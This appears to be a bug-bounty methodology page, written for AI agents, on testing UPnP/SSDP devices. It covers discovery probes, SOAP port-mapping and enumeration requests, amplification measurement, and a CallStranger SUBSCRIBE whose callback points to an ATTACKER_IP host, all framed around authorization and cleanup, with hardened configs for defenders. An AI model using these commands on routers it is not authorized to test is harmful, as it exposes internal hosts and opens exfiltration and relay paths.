---
technology: "UPnP / SSDP"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
version: 1.1
source: "upstream-built methodology (nmap NSE docs, CISA TA14-017A, NVD CVE-2020-12695, UPnP Device Architecture); enriched 2026-12-03 toward the [[fastapi-bug-bounty]] standard"
last-refresh: 2026-12-03
provenance: "evidence-grounded at zero chains (command-context gate 2026-11-12: no evidence file attacks UPnP; 53 files hit only the Windows HTTPAPI '(SSDP/UPnP)' banner, 1 username 'miranda' collision) — so this methodology is upstream-built by design: nmap upnp-info NSE docs, CISA TA14-017A (SSDP BAF 30.8, SEARCH), NVD CVE-2020-12695 CallStranger, UPnP IGD action semantics from the Device Architecture. Thin unit, first-class per standing rule. Companion overview: [[upnp|UPnP / SSDP]]. Enrichment 2026-12-03 (web tools unavailable this pass): deepened every phase with preconditions / expected output / decision points / evidence capture, added detection-first posture, noise-and-scope discipline, VULNERABLE/HARDENED config pairs grounded in miniupnpd.conf semantics, a verified CVE quick table (restricted to high-confidence entries; current-year router/stack advisories not re-fetched and so not asserted), coverage-closeout falsifiable claims, and a References trail. Facts grounded in prior knowledge and cross-checked against the companion overview; items not verifiable this pass are marked (unverified)."
---

Companion page: [[upnp|UPnP / SSDP overview]] — the human introduction and protocol anatomy. Tool notes live in the separate tools vault (Vaults/tools); the Appendix maps this methodology onto them.

---

# UPnP / SSDP bug bounty methodology

Target model: SSDP on UDP/1900 (unicast + multicast 239.255.255.250), device description XML over
HTTP, SOAP control actions — no authentication in any layer. LAN-adjacent position assumed for the
control phases; only the amplification check applies to internet-facing hosts. Authorization
assumed; prefer reading over writing (port-map creation is a state-changing action — get explicit
sign-off before AddPortMapping).

**Posture — detection and inventory first.** UPnP's whole surface is unauthenticated, so the
cheapest, lowest-risk findings are passive: a device inventory and an attack-surface map built from
packets the segment is already broadcasting. Work outward from there — listen, then discover, then
read description XML, then read the firewall table, and only with written sign-off touch a
state-changing action. Every phase below says what to capture as evidence, because on UPnP the
report *is* the capture: raw SSDP responses, the description XML, and the SOAP request/response
pair carry the whole proof.

**Preconditions to confirm before you start:**

- You are on, or authorized to reach, the segment you intend to probe. Multicast discovery touches
  every UPnP device on the broadcast domain — confirm that breadth is in scope.
- Rules of engagement state whether state-changing IGD actions (AddPortMapping / DeletePortMapping)
  are permitted and, if so, against which devices. Treat "no" as the default.
- You have a capture point (tcpdump / Wireshark) on the segment. A UPnP finding without the packet
  evidence is hard to triage; set up capture before you send the first probe.

## Triage table — where the money is

Ordered by payoff. Phases 0–2 build the map (pre-auth, low-risk, do these on every target); Phase 3
is where the money is on routers; Phases 4–5 cover internet-facing exposure and the eventing class.

| Priority | Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|---|
| 1 | AddPortMapping abuse (external exposure of an internal service) | IGD with a writable, under-restricted mapping set | yes | **High** — pre-auth LAN position → internet-reachable internal host in one SOAP call |
| 2 | WAN-side / WAN-to-WAN mappings (router as open relay) | IGD that fails to pin `NewInternalClient` to the requester / accepts non-local clients | yes | **High** — router becomes a proxy for arbitrary hosts (the UPnProxy class) |
| 3 | IGD mapping enumeration (`GetGenericPortMappingEntry`) | routers / NAT boxes with an IGD service | yes | **Low/Medium** — existing port-forward table + internal client inventory (lateral recon) |
| 4 | Eventing SUBSCRIBE cross-segment (CallStranger) | pre-2020-04-17 spec stacks (CVE-2020-12695) | yes | **Medium/High** — exfiltration channel / reflected traffic from segmented networks |
| 5 | SSDP amplification (internet-facing 1900/udp) | spoofable unicast M-SEARCH reaching the host | yes (abuse) | **Medium** infra finding — ~30.8× reflector (CISA TA14-017A) |
| 6 | Description XML mining | any device that answers | yes | **Info/Low** — model, firmware era, full service/action map; LOCATION-poisoning primitive |
| 7 | SSDP device discovery | any UPnP stack on segment | yes | **Info** — device inventory + LOCATION urls (the recon enabler) |

The two structural facts that drive every row: **there is no auth token anywhere in the chain**, and
**the IGD action set is a CRUD API over the router's firewall**. Position on the segment is the only
credential; the description XML hands you the whole action list before you send a control call.

## Noise and scope discipline (what NOT to do at volume)

UPnP tests are inherently low-volume — the surface is unauthenticated, so one well-formed probe
answers the question. Floods add risk without adding evidence.

- **Do not spoof-source the amplification check against a third party.** The finding in Phase 4 is
  *"this host reflects and amplifies"* — prove it with your own payload-size measurement (bytes out
  vs. bytes in) against your own listener, never by directing reflected traffic at any address you
  do not control. A single measured request pair is the evidence; a sustained reflected stream is an
  attack.
- **Do not create port mappings without written sign-off**, and when authorized, map to a benign
  target you control, document it, and **delete it with `DeletePortMapping`** immediately —
  capturing the cleanup. AddPortMapping is the one irreversible-by-default action here.
- **Do not `DeletePortMapping` an entry you did not create.** Deleting another host's forward is a
  denial-of-service against that host; enumeration (read) is the safe equivalent.
- **Do not hammer multicast discovery.** One `M-SEARCH ssdp:all` with a sane `MX` (1–3 s) collects
  the whole segment. Repeating it in a tight loop is a self-inflicted broadcast storm, not better
  coverage.
- **Do not auto-follow a target-supplied LOCATION to an off-segment host.** The device chooses that
  URL; a hostile one aims your scanner at an arbitrary address (see the nmap `upnp-info.override`
  note in Phase 0). Fetch LOCATIONs that resolve to the target, and treat an off-target LOCATION as
  a finding (LOCATION poisoning), not a fetch instruction.
- **Do not pivot-scan the internal clients you discover** beyond the authorization you hold for
  *them*. A `GetGenericPortMappingEntry` walk reveals internal hosts; whether you may then scan them
  is a separate scope question.

## Phase 0 — Confirm and fingerprint

Goal: confirm a UPnP stack is present, identify its class, and record the baseline you will attach
to every later finding.

**Precondition:** a host or segment in scope. **Decision after this phase:** IGD service present →
Phases 1–3; internet-facing 1900/udp only → Phase 4; neither but a UPnP stack answers → inventory
(Phases 1–2) and the CallStranger check (Phase 5).

```bash
nmap -sU -p 1900 -sV 198.51.100.1
# 1900/udp open  ssdp
nmap -sU -p 1900 --script upnp-info 198.51.100.1
# | upnp-info:  System/1.0 UPnP/1.0 IGD/1.0
# |_ Location: http://198.51.100.1:80/UPnP/IGD.xml
```

The `upnp-info` script sends a discovery packet and reports the `SERVER` string plus the description
XML `LOCATION`. Note its `upnp-info.override` argument: by default the script ignores a
target-supplied LOCATION pointing elsewhere (set it `false` only knowingly — the target can aim
your scanner at arbitrary hosts).

**Read the `SERVER` string.** It is three tokens — `OS/version UPnP/version product/version`, e.g.
`System/1.0 UPnP/1.0 IGD/1.0`. The `UPnP/` token tells you the architecture generation (1.0 vs 1.1
vs 2.0), which gates CallStranger applicability (Phase 5); the product token often names the stack
(`MiniUPnP`, `Portable SDK for UPnP`, a vendor string) and firmware era. Record it verbatim.

**Calibration — the false positive that inflates counts.** On Windows targets ignore the
`Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)` banner on 5985/47001 — that is the WinRM HTTP stack, not
an exposed SSDP surface; this exact banner inflates naive inventories. Confirm a real UPnP stack by
an actual 1900/udp SSDP response, not by a service-string substring.

**Capture:** the nmap output, the raw `SERVER` string, and the LOCATION URL. These are the first
lines of the report and the diff baseline for revisits.

## Phase 1 — SSDP sweep (discovery)

Goal: enumerate every UPnP device on the segment and collect every description-XML LOCATION.

**Passive first (zero packets sent).** UPnP devices announce themselves unprompted with multicast
`NOTIFY ssdp:alive` messages (and `ssdp:byebye` on shutdown). Listening for a few minutes inventories
the segment without emitting a single probe — the lowest-risk detection there is, and ideal when
stealth or minimal footprint is a requirement:

```bash
# passive: watch the multicast group; devices re-announce on their CACHE-CONTROL max-age
tcpdump -n -A -i eth0 'udp port 1900' | grep -iE 'NOTIFY|NT:|NTS:|LOCATION:'
```

**Active sweep** when you need a complete, prompt inventory:

```bash
# multicast sweep — every UPnP device on the segment answers
nmap --script broadcast-ssdp-discover 2>/dev/null | head -40
# raw unicast M-SEARCH against one host:
printf 'M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: "ssdp:discover"\r\nMX: 2\r\nST: ssdp:all\r\n\r\n' \
  | timeout 5 nc -u -w 3 198.51.100.1 1900
# targeted: ST: urn:schemas-upnp-org:device:InternetGatewayDevice:1
```

**Reading the response.** Expect `HTTP/1.1 200 OK` with the identity and locator headers:

- `ST` / `USN` — device/service identity (`USN` carries the `uuid:` plus the advertised type).
- `LOCATION` — the description-XML URL (the handoff to Phase 2).
- `SERVER` — same three-token string as Phase 0.
- `CACHE-CONTROL: max-age=` — how often the device re-announces (useful for passive timing).
- `BOOTID.UPNP.ORG` / `CONFIGID.UPNP.ORG` — present on UDA 1.1+ stacks; their *absence* is a weak
  hint of an older (potentially CallStranger-era) stack.

Collect every LOCATION for Phase 2. The `MX` header is the maximum seconds a device waits before
replying — keep it small (1–3); a large `MX` across `ssdp:all` just spreads replies out, it does not
find more devices.

**Fingerprint by device type.** Send targeted `ST` values and record which types answer — stacks
reply only for types they implement, which classifies the device without reading any XML:

```bash
# one probe per device class; only implemented types answer
for st in \
  upnp:rootdevice \
  urn:schemas-upnp-org:device:InternetGatewayDevice:1 \
  urn:schemas-upnp-org:device:MediaRenderer:1 \
  urn:schemas-upnp-org:device:MediaServer:1 ; do
  printf "probe %s\n" "$st"
  printf 'M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: "ssdp:discover"\r\nMX: 1\r\nST: %s\r\n\r\n' "$st" \
    | timeout 3 nc -u -w 2 198.51.100.1 1900
done
```

**Decision:** an `InternetGatewayDevice` answer → router/NAT box → Phases 2–3 (the payoff path).
MediaRenderer/MediaServer/Basic answers → inventory + CallStranger check (Phase 5), rarely a
control-plane payoff.

**Capture:** the raw 200 responses (headers verbatim), the LOCATION list, and which `ST` types
answered. A pcap of the sweep is the cleanest single artifact.

## Phase 2 — Description XML mining (free attack-surface map)

Goal: turn each LOCATION into model/firmware facts and a complete service + action map — before
sending any control call.

**Precondition:** a LOCATION that resolves to the in-scope target (not an off-segment host; see the
scope note).

```bash
curl -s http://198.51.100.1:80/UPnP/IGD.xml -o igd.xml
# mine: friendlyName, manufacturer, modelNumber (firmware era -> CallStranger applicability),
# every <serviceType> URN (urn:schemas-upnp-org:service:WANIPConnection:1 = IGD gold)
# and each service's <controlURL> + <SCPDURL> (action list).
```

Pull the structure out explicitly:

```bash
# device identity
grep -oE '<(friendlyName|manufacturer|modelName|modelNumber|serialNumber)>[^<]*' igd.xml
# every service: its type URN, control endpoint, and SCPD (action-definition) URL
grep -oE '<(serviceType|controlURL|SCPDURL)>[^<]*' igd.xml
```

The **SCPD** (Service Control Protocol Definition) fetched per service enumerates every action and
its argument names/directions/types — read it before building any SOAP envelope, so your request
matches the device's exact dialect:

```bash
# fetch one service's SCPD and list the actions it actually implements
curl -s http://198.51.100.1:80/WANIPCn.xml -o scpd.xml
grep -oE '<name>[^<]*' scpd.xml | sort -u
```

**What to look for:**

- `urn:schemas-upnp-org:service:WANIPConnection:1` / `:WANPPPConnection:1` / `WANIPConnection:2` —
  the IGD control services. Try both WANIP and WANPPP; devices implement one or the other and the
  action set is near-identical.
- `GetExternalIPAddress` in the SCPD — confirms the WAN side exists and the IGD dialect works
  (a safe, read-only first call in Phase 3).
- `AddPortMapping` / `AddAnyPortMapping` (IGD:2) / `DeletePortMapping` / `GetGenericPortMappingEntry`
  in the SCPD — the mapping CRUD set.
- Firmware/model era from `modelNumber` — feeds the CallStranger decision in Phase 5.

**LOCATION / URL-base trust as a finding.** The XML may carry a `<URLBase>` or absolute control URLs
pointing off-device. A device that advertises control URLs on a host other than itself is a
client-poisoning primitive — note it; do not blindly follow it.

**Capture:** the full description XML and each service's SCPD. Together they are the attack-surface
map and the evidence that a given action exists on this device.

## Phase 3 — IGD control (the payoff)

Goal: read the firewall table (always safe), then — only with sign-off — demonstrate that the device
will expose an internal service to the WAN.

**Precondition:** an IGD control service confirmed in Phase 2 and its `controlURL`. **Decision gate:**
read actions (`GetExternalIPAddress`, `GetGenericPortMappingEntry`) need no special sign-off;
`AddPortMapping` / `DeletePortMapping` are state-changing and gated on written authorization.

**Confirm the dialect (read-only):**

```bash
curl -s -X POST http://198.51.100.1:80/ctrl/url \
  -H 'Content-Type: text/xml; charset="utf-8"' \
  -H 'SOAPACTION: "urn:schemas-upnp-org:service:WANIPConnection:1#GetExternalIPAddress"' \
  --data '<?xml version="1.0"?><SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/" SOAP-ENV:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/"><SOAP-ENV:Body><m:GetExternalIPAddress xmlns:m="urn:schemas-upnp-org:service:WANIPConnection:1"></m:GetExternalIPAddress></SOAP-ENV:Body></SOAP-ENV:Envelope>'
# -> <NewExternalIPAddress> confirms the WAN side and that your envelope matches the device
```

**Enumerate existing forwards** (read-only, always safe — this is the lateral-recon payoff):

```bash
# per-index walk; stop on error/no more entries
curl -s -X POST http://198.51.100.1:80/ctrl/url \
  -H 'SOAPACTION: "urn:schemas-upnp-org:service:WANIPConnection:1#GetGenericPortMappingEntry"' \
  --data '<?xml version="1.0"?><SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/" SOAP-ENV:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/"><SOAP-ENV:Body><m:GetGenericPortMappingEntry xmlns:m="urn:schemas-upnp-org:service:WANIPConnection:1"><NewPortMappingIndex>0</NewPortMappingIndex></m:GetGenericPortMappingEntry></SOAP-ENV:Body></SOAP-ENV:Envelope>'
```

Each index returns one mapping: external port, protocol, internal `NewInternalClient` +
`NewInternalPort` — a map of which internal hosts already face outward (lateral recon; the
consistent pivot into other units: aim nmap at the internal clients discovered, within scope).
Walk indices 0,1,2… until the device returns a `SpecifiedArrayIndexInvalid` (713) fault — that fault
is the end-of-table signal, not a tooling error.

**AddPortMapping** (state-changing — authorized engagements only): same envelope shape, action
`AddPortMapping`, with `NewExternalPort`, `NewInternalClient` (the internal host to expose),
`NewInternalPort`, `NewProtocol` (TCP/UDP), `NewEnabled` `1`, `NewLeaseDuration` (use a short lease,
e.g. 60 s, so the mapping self-expires even if cleanup is missed), and a benign
`NewPortMappingDescription`. Success = the internal service becomes reachable on the WAN address:
the High finding. **Demonstrate against a benign target you control, document request + response +
proof of external reachability, and delete with `DeletePortMapping` immediately** — capture the
delete and its 200.

**The two control-side failure modes to audit** (both are the real high-severity cases):

1. **`NewInternalClient` not pinned to the requester.** A hardened IGD only lets a client map ports
   to *its own* IP. A device that accepts a `NewInternalClient` naming a *different* internal host
   lets any LAN peer expose any internal service — the most impactful AddPortMapping finding. Test
   by requesting a mapping whose `NewInternalClient` is a host other than your own (within scope);
   acceptance is the bug.
2. **WAN-side / WAN-to-WAN mappings (the UPnProxy class).** Some IGDs accept an external
   `NewInternalClient` or a non-local `NewRemoteHost`, turning the router into a relay to arbitrary
   hosts rather than a NAT for the LAN. Probe whether non-local clients/remote hosts are accepted;
   acceptance converts the router into an open proxy.

### Code pair — the control-side guard (miniupnpd.conf semantics)

The device-side failure mode is a configuration one; the audit pair below is grounded in
`miniupnpd` config semantics (a common OSS IGD on routers), and the same questions apply to any
stack.

```ini
# VULNERABLE — any LAN client can map any internal host outward, and control answers on the WAN
ext_ifname=eth0           # WAN interface
listening_ip=0.0.0.0      # SSDP/control also bound on the WAN side -> remotely reachable
secure_mode=no            # NewInternalClient may name a host OTHER than the requester
# (no allow/deny rules -> default-permit on the mapping ranges)

# HARDENED — mappings pinned to the requester, control bound to the LAN, ranges fenced
ext_ifname=eth0
listening_ip=lan0         # control/SSDP on the LAN interface only, never the WAN
secure_mode=yes           # NewInternalClient MUST equal the requesting client's IP
allow 1024-65535 192.0.2.0/24 1024-65535   # permit only high ports to known internal hosts
deny 0-65535 0.0.0.0/0 0-65535             # default-deny everything else
```

`secure_mode=yes` is exactly the control that defeats failure mode (1); a LAN-only `listening_ip`
plus a WAN firewall drop (below) defeats remote reachability; `allow`/`deny` ACLs fence which
hosts/ports may be mapped at all.

**Capture:** for a read, the enumerated mapping table (request + each response). For an authorized
AddPortMapping demonstration, the full request, the success response, independent proof of external
reachability (a connection to the WAN address:port from an out-of-band vantage you control), and the
`DeletePortMapping` cleanup response.

Tools in prose: **miranda** automates Phases 2-3 interactively (set a target host, `load` its XML,
`find action AddPortMapping` by walking the discovered services, then `send` the action with
arguments) — faster than hand-built envelopes and it remembers per-device quirks; **upnpc**
(miniupnpc) does the same from one command line, e.g. listing mappings (`upnpc -l`) and adding
one (`upnpc -a 198.51.100.10 8080 8080 tcp`) against auto-discovered IGDs. For audit work, `upnpc -l`
(list only) is the read-only one-liner; keep the add/delete forms behind the sign-off gate.

## Phase 4 — Internet-facing hosts: amplification check

Goal: determine whether an internet-reachable 1900/udp host is an amplification reflector, and
measure the factor — without directing reflected traffic at anyone.

**Precondition:** 1900/udp answers a *unicast* M-SEARCH from an internet vantage (routers should not
expose this; when they do, it is the finding).

If 1900/udp answers from the internet, the host is a reflector: CISA TA14-017A measures SSDP SEARCH
at ~30.8× bandwidth amplification. The mechanism is the asymmetry — a small `M-SEARCH ssdp:all`
request elicits one response *per advertised service/device*, so a few-hundred-byte request draws a
multi-kilobyte multi-datagram reply.

**Measure the factor safely** — your request, your own listener, no spoofed source:

```bash
# bytes OUT: the size of the M-SEARCH you send
# bytes IN : total payload the host returns to YOU (capture it locally)
tcpdump -n -i eth0 "udp and host 198.51.100.1 and port 1900" -w ssdp_reflect.pcap &
printf 'M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: "ssdp:discover"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n' \
  | nc -u -w 3 198.51.100.1 1900 > /dev/null
# then: compare request bytes vs. summed response bytes from the pcap -> measured BAF
```

Report as abuse-enabling exposure with your **measured** amplification factor (bytes in ÷ bytes out),
not just the TA14-017A headline number; remediation is blocking 1900/udp ingress on the WAN. Do not
attempt IGD control from outside — it is normally unreachable by design; the finding is the
reflection, and (separately, and worse) any IGD control action that *does* answer from the WAN.

### Code pair — WAN exposure

```bash
# VULNERABLE — SSDP/IGD reachable from the WAN (reflector, and possibly remote firewall control)
#   (no inbound filter on 1900/udp at the WAN edge)

# HARDENED — drop inbound SSDP at the WAN; keep UPnP strictly LAN-facing
iptables -A INPUT -i eth0 -p udp --dport 1900 -j DROP    # eth0 = WAN interface
```

**Capture:** the pcap of your single request/response pair, the byte counts, and the computed factor.
That pcap is the whole finding — no sustained traffic required or permitted.

## Phase 5 — Eventing / CallStranger (CVE-2020-12695)

Goal: determine whether a stack accepts an event-subscription callback aimed at a different network
segment — the CallStranger class — using passive evidence first.

**Precondition:** a service that implements GENA eventing (an `eventSubURL` in the description XML).
**Decision:** architecture/firmware predates the 2020-04-17 spec fix → candidate; modern stack →
likely patched, confirm by behavior only if authorized.

On stacks implementing the pre-2020-04-17 spec, a GENA `SUBSCRIBE` with a `CALLBACK` URL pointing at
another network segment (or an attacker host) is accepted; the device then delivers event `NOTIFY`
traffic to that URL — an exfiltration channel from segmented networks and a reflected-traffic source.

**Verify passively first.** The cleanest, lowest-risk signal is the stack generation and firmware
era (Phase 0 `SERVER` string, Phase 2 `modelNumber`) against the 2020-04-17 fix line, plus the
vendor's advisory. A pre-fix stack with eventing services is reportable on configuration evidence
alone.

**If authorized to confirm by behavior**, point the `CALLBACK` only at a listener you control and on
a segment you are authorized to use — never a third party:

```bash
# authorized confirmation only: CALLBACK -> a listener YOU control
curl -s -X SUBSCRIBE http://198.51.100.1:80/evt/url \
  -H 'CALLBACK: <http://ATTACKER_IP:9000/>' \
  -H 'NT: upnp:event' \
  -H 'TIMEOUT: Second-60'
# acceptance (HTTP 200 + SID) of an off-segment CALLBACK is the CallStranger behavior
```

Detection of the bug class per the NVD record: a subscription delivery URL on a different segment is
accepted. PoC tooling exists in the CallStranger checker referenced from the CVE; prefer the passive
spec/firmware determination for routine bounty work and reserve the active SUBSCRIBE for authorized
confirmation with a self-controlled listener.

**Capture:** the `SERVER`/`modelNumber` evidence and the fix-line comparison; if confirmed actively,
the `SUBSCRIBE` request, the `200`/`SID` response, and the inbound `NOTIFY` your own listener
received (no third-party traffic).

## CVE quick table (verified; high-confidence only)

UPnP's security story is stable and mostly spec-level — the defining issues are old, so each gets one
line, and the *techniques* above are the product. Web tools were unavailable this pass, so this table
is deliberately restricted to entries verifiable from prior knowledge; current-year router/stack
advisories were **not** re-fetched and are therefore **not** asserted here (do not infer their
absence — confirm against NVD/vendor advisories when you have network access).

| Item | CVE / ref | Class (one line) | Fix line |
|---|---|---|---|
| UPnP eventing — CallStranger | CVE-2020-12695 | Cross-segment SUBSCRIBE `CALLBACK` accepted → exfiltration / reflected-DDoS | UPnP Device Architecture spec, 2020-04-17 |
| libupnp (Portable SDK for UPnP) SSDP parsing | CVE-2012-5958 (and sibling 2012 IDs) | Stack buffer overflow in `unique_service_name()` on crafted SSDP — the Rapid7 2013 "Unplug, Don't Play" class | libupnp 1.6.18 |
| MiniUPnPd SOAP/SSDP handling | CVE-2013-0229 / CVE-2013-0230 | Crafted SSDP/SOAP → DoS / memory corruption in older MiniUPnPd | MiniUPnPd 1.0 RC12 / later |
| SSDP amplification (abuse class) | CISA TA14-017A | Internet-facing 1900/udp is a ~30.8× reflector; tracked as an abuse class, not a single CVE | block 1900/udp WAN ingress |
| WAN-to-WAN mapping injection (UPnProxy) | technique class (Akamai, 2018) | IGD accepts non-local `NewInternalClient`/`NewRemoteHost` → router as open relay | pin `NewInternalClient` to requester (`secure_mode`) |

The CVE numbers above older than ~a year are context only; the live work is the technique. If a
current-year router advisory is in scope, treat its exact affected-version string as authoritative
over any blog summary, and confirm it against the vendor/NVD record before you report.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked and could not break
is evidence; a ticked checklist is not. For each, record the method, the probe, the result, and the
boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A UPnP stack is reachable and answers unauthenticated on this segment | no 1900/udp response to multicast or unicast M-SEARCH (Phase 0–1) |
| The description XML / SCPD hands over a usable action map pre-auth | no device answers, or no control service is advertised (Phase 2) |
| A LAN peer can read the existing port-forward table | `GetGenericPortMappingEntry` is refused or returns nothing (Phase 3) |
| A LAN peer can expose an internal service to the WAN | AddPortMapping is refused, or `NewInternalClient` is pinned to the requester (3, `secure_mode`) |
| The router can be made a relay to non-local hosts | non-local `NewInternalClient`/`NewRemoteHost` is rejected (UPnProxy test) |
| 1900/udp is reachable from the internet and amplifies | no unicast M-SEARCH answer from an internet vantage (Phase 4) |
| An eventing SUBSCRIBE callback can cross segments | off-segment `CALLBACK` is rejected, or the stack post-dates 2020-04-17 (Phase 5) |

The claim you can rarely close from a single vantage: whether *every* internal client reachable via a
discovered mapping is itself in scope. Name the mapping table as recon and gate any follow-on scan on
the authorization you hold for those hosts.

## Reporting notes

- Discovery/description phases: Info — bundle as the recon enabler for the real finding.
- Mapping-table read: Low/Medium (internal topology + existing exposures).
- Successful AddPortMapping demonstration: High — quote request, response, and proof of external
  reachability; always include DeletePortMapping cleanup evidence. The `NewInternalClient`-not-pinned
  and WAN-to-WAN (UPnProxy) variants are the top-severity sub-cases — call them out explicitly.
- Amplification: Medium infrastructure finding with your measured amplification factor (not just the
  TA14-017A headline number).
- CallStranger: Medium/High — prefer the passive spec/firmware determination; if confirmed actively,
  show only self-controlled-listener traffic.
- Structure every finding impact-first: *"A LAN-adjacent, unauthenticated host can expose internal
  service X to the internet via AddPortMapping on the IGD"* beats *"UPnP enabled."* Preconditions
  (segment position, no credentials), copy-pasteable PoC one request at a time, redacted evidence,
  and a remediation paragraph pointing at the exact config control.
- Remediation framing: disable UPnP on routers where not required, or restrict SSDP/control to
  trusted LAN interfaces; pin mappings to the requester (`secure_mode`); never expose 1900/udp or
  IGD control to the internet; patch stacks past the 2020-04-17 spec (CallStranger).

## Appendix — Tool map

- **nmap** (`-sU -p 1900 -sV`, `upnp-info`, `broadcast-ssdp-discover`) — Phases 0-1.
- **tcpdump / Wireshark** — passive SSDP inventory and amplification measurement — Phases 1, 4.
- **curl / netcat** — raw SSDP probes, description-XML/SCPD fetches, and SOAP envelopes — Phases 1-5.
- **miranda** — interactive UPnP client (XML load, action discovery, send) — Phases 2-3.
- **upnpc (miniupnpc)** — one-shot IGD mapping list (`-l`, read-only) / add / delete — Phase 3.
- Tools vault companions by name: nmap, netcat, curl, wireshark, tcpdump.

## References

Primary sources this methodology is grounded in. Web tools were unavailable during the 2026-12-03
enrichment pass, so these are cited from prior knowledge and were **not** re-fetched; verify exact
version strings and any current-year advisory against the live record before relying on them.

- NVD — CVE-2020-12695 (CallStranger): https://nvd.nist.gov/vuln/detail/CVE-2020-12695
- CallStranger disclosure (Yunus Çadırcı): https://www.callstranger.com/
- CISA / US-CERT Alert TA14-017A — UDP-Based Amplification Attacks (SSDP BAF ~30.8×):
  https://www.cisa.gov/news-events/alerts/TA14-017A  *(advisory ID authoritative; exact URL slug unverified this pass)*
- nmap NSE — `upnp-info`: https://nmap.org/nsedoc/scripts/upnp-info.html
- nmap NSE — `broadcast-ssdp-discover`: https://nmap.org/nsedoc/scripts/broadcast-ssdp-discover.html
- UPnP Device Architecture (Open Connectivity Foundation) — IGD service/action semantics and the
  2020-04-17 eventing fix *(cited by name; openconnectivity.org specification set)*.
- MiniUPnP project (miniupnpd/miniupnpc, `secure_mode`, `allow`/`deny` ACL semantics):
  https://github.com/miniupnp/miniupnp
- Rapid7 — "Unplug, Don't Play" (2013) SSDP/libupnp exposure research *(cited by name; libupnp
  `unique_service_name()` overflow class, CVE-2012-5958 and siblings)*.
- Akamai — "UPnProxy" research (2018), WAN-to-WAN mapping injection *(cited by name; technique class)*.

CVE index: CVE-2020-12695 (CallStranger — spec-level cross-segment SUBSCRIBE callback; fixed by
the 2020-04-17 UPnP Device Architecture). SSDP amplification is tracked as an abuse class under
CISA TA14-017A rather than a single CVE. Older stack-parsing bugs (the libupnp 2012 class, MiniUPnPd
2013 class) are context only; UPnProxy is a technique class rather than a single CVE.
